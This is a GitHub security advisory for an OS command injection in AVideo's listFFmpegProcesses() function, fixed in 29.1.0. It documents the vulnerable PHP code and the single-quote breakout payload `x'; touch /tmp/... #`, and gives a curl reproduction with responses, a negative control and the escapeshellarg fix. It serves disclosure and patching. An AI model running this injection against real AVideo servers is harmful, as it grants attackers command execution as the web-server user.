---
id: "ghsa-j44m-77cc-p3cc"
title: "GHSA-j44m-77cc-p3cc: AVideo API vulnerable to OS command injection through an unescaped FFmpeg process keyword"
aliases:
  - "GHSA-j44m-77cc-p3cc"
  - "CVE-2026-63304"
order: 79738876
ghsa:
  id: "GHSA-j44m-77cc-p3cc"
  severity: "HIGH"
  published: "2026-11-23T22:06:28Z"
  modified: "2026-11-24T20:54:44Z"
  ecosystems:
    - "Packagist"
  packages:
    - "wwbn/avideo"
  cwes:
    - "CWE-78"
---

# GHSA-j44m-77cc-p3cc: AVideo API vulnerable to OS command injection through an unescaped FFmpeg process keyword

| Field | Value |
| --- | --- |
| Advisory | GHSA-j44m-77cc-p3cc |
| Aliases | CVE-2026-63304 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) |
| Published | 2026-11-23T22:06:28Z |
| Modified | 2026-11-24T20:54:44Z |
| Reviewed by GitHub | 2026-11-23T22:06:28Z |
| Published by NVD | 2026-11-03T18:18:03Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | wwbn/avideo | introduced 0, fixed 29.1.0 |  |

## Details

##### Summary

The helper `listFFmpegProcesses($keyword)` in `plugin/API/standAlone/functions.php` builds a shell pipeline by interpolating `$keyword` inside single quotes and running it with `exec()`:

```php
$command .= " | grep '$keyword'";
exec($command, $output, $status);
```

The two callers in `plugin/API/standAlone/ffmpeg.json.php` (the `list` mode and the `isKeywordRunning` mode) pass the RAW decrypted `codeToExec` field, not the sanitized `$keyword` variable that the endpoint allowlists elsewhere. Because the value is placed inside a single-quoted shell context with no escaping, a payload that closes the quote (for example `x'; touch /tmp/marker #`) breaks out and injects an arbitrary command that runs via `exec()`'s `/bin/sh -c`. An attacker who can craft a valid encrypted payload achieves OS command execution as the web-server user.

##### Vulnerable code

Sink — `plugin/API/standAlone/functions.php`, `listFFmpegProcesses()` (around lines 139-147):

```php
function listFFmpegProcesses($keyword = '')
{
    $command = "ps -eo pid,etime,%cpu,%mem,cmd | grep '[f]fmpeg'";

    if (!empty($keyword)) {
        $command .= " | grep '$keyword'";   // $keyword interpolated inside single quotes, unescaped
    }

    exec($command, $output, $status);       // runs via /bin/sh -c
```

Callers — `plugin/API/standAlone/ffmpeg.json.php` pass the RAW decrypted field, bypassing the allowlisting applied to the local `$keyword` variable. That local variable is built at line ~136 as `$keyword = preg_replace('/[^a-zA-Z0-9_-]/', '', $codeToExec->keyword)`, but the two callers below never use it:

```php
// list mode (line ~221)
$list = listFFmpegProcesses($codeToExec->keyword);

// isKeywordRunning mode (line ~341)
$list = listFFmpegProcesses($codeToExec->isKeywordRunning);
```

Neither mode is gated by the `$isStandAlone` check that guards the `deleteFolder` / `deleteFile` modes, so both run on any AVideo instance.

##### Reachability

Reached by sending a `codeToExec` payload with either `list = 1` and a malicious `keyword`, or with a malicious `isKeywordRunning` value. Both modes call `listFFmpegProcesses()` with the raw field before any allowlist is applied to it.

##### Privilege required

Same trust boundary as the parent command-injection fix in this endpoint: an attacker who can craft a valid encrypted `codeToExec` payload with a valid `APISecret`. `_decryptString()` calls the platform `decryptString` API (AES-256-CBC; key = `hash('sha256', $global['saltV2'])`, iv = `substr(hash('sha256', $global['systemRootPath']), 0, 16)`), and the payload is accepted when `payload->time` is within the last 30 seconds. No interactive login is required.

##### Reproduction (end-to-end, against master HEAD)

Deployed the master HEAD source (commit `8eaca9d5`, dated 2026-06-30) in a PHP 8.2 / Apache container backed by MySQL 8.0, ran the genuine platform installer, enabled the API plugin, and confirmed the `decryptString` / `isAPISecretValid` platform APIs live over HTTP. `APISecret` is `md5($global['salt'] . $global['systemRootPath'] . 'API')`.

A `codeToExec` was encrypted (`encryptString()`) with:
- `time` = now
- `list` = 1
- `keyword` = `x'; touch /tmp/avideo_kw_rce_1782909694_20509 #`

POST:

```
curl -s -X POST "http://<host>/plugin/API/standAlone/ffmpeg.json.php" \
  --data-urlencode "APISecret=<APISecret>" \
  --data-urlencode "codeToExecEncrypted=<encrypted codeToExec>"
```

Verbatim response (normal list output while the injection ran as a side effect):

```
{"error":false,"msg":"","list":[]}
```

The injected `touch` ran (marker created by the web-server user):

```
-rw-r--r-- 1 www-data www-data 0 Jul  1 12:41 /tmp/avideo_kw_rce_1782909694_20509
```

Same result through the `isKeywordRunning` mode (payload `x'; touch /tmp/avideo_ikr_rce_1782909715_3303 #`):

```
{"error":true,"msg":"No FFmpeg process found with the given keyword","isRunning":false,"keyword":"x'; touch /tmp/avideo_ikr_rce_1782909715_3303 #"}
-rw-r--r-- 1 www-data www-data 0 Jul  1 12:41 /tmp/avideo_ikr_rce_1782909715_3303
```

Negative control (benign alphanumeric keyword `benignkw123`, `list` mode): same code path, marker NOT created:

```
{"error":false,"msg":"","list":[]}
ls: cannot access '/tmp/avideo_kwneg_1782909713_28529': No such file or directory
```

Patched re-run (after applying `escapeshellarg()` as below): the injection is neutralized and the marker is NOT created:

```
{"error":false,"msg":"","list":[]}
ls: cannot access '/tmp/avideo_kw_rce_PATCHED_1782909782_8294': No such file or directory
```

##### Impact

Arbitrary OS command execution on the AVideo host as the web-server user (the account that owns the application files, configuration, database credentials, and `saltV2`). An attacker can read and modify site data, pivot to the database, and persist. This is a distinct sink (the `grep` single-quote breakout in `listFFmpegProcesses`) from the completion-hook concatenation elsewhere in the same endpoint, and it is reachable through two different modes.

##### Suggested fix

Escape the keyword at the shell boundary in `listFFmpegProcesses()`:

```php
if (!empty($keyword)) {
    $command .= " | grep " . escapeshellarg($keyword);
}
```

Alternatively, have the `list` / `isKeywordRunning` callers pass the already-allowlisted `$keyword` value instead of the raw decrypted field. Escaping inside `listFFmpegProcesses()` is preferred because it protects every caller.

##### Credit

Reported by tonghuaroot.

## References

- WEB: <https://github.com/WWBN/AVideo/security/advisories/GHSA-j44m-77cc-p3cc>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-63304>
- WEB: <https://github.com/WWBN/AVideo/commit/7559ddf72f48684cc40ae78be9cebcaa07f5fa06>
- PACKAGE: <https://github.com/WWBN/AVideo>
- WEB: <https://github.com/WWBN/AVideo/releases/tag/v29.1.0>
- WEB: <https://www.vulncheck.com/advisories/avideo-through-os-command-injection-via-listffmpegprocesses>
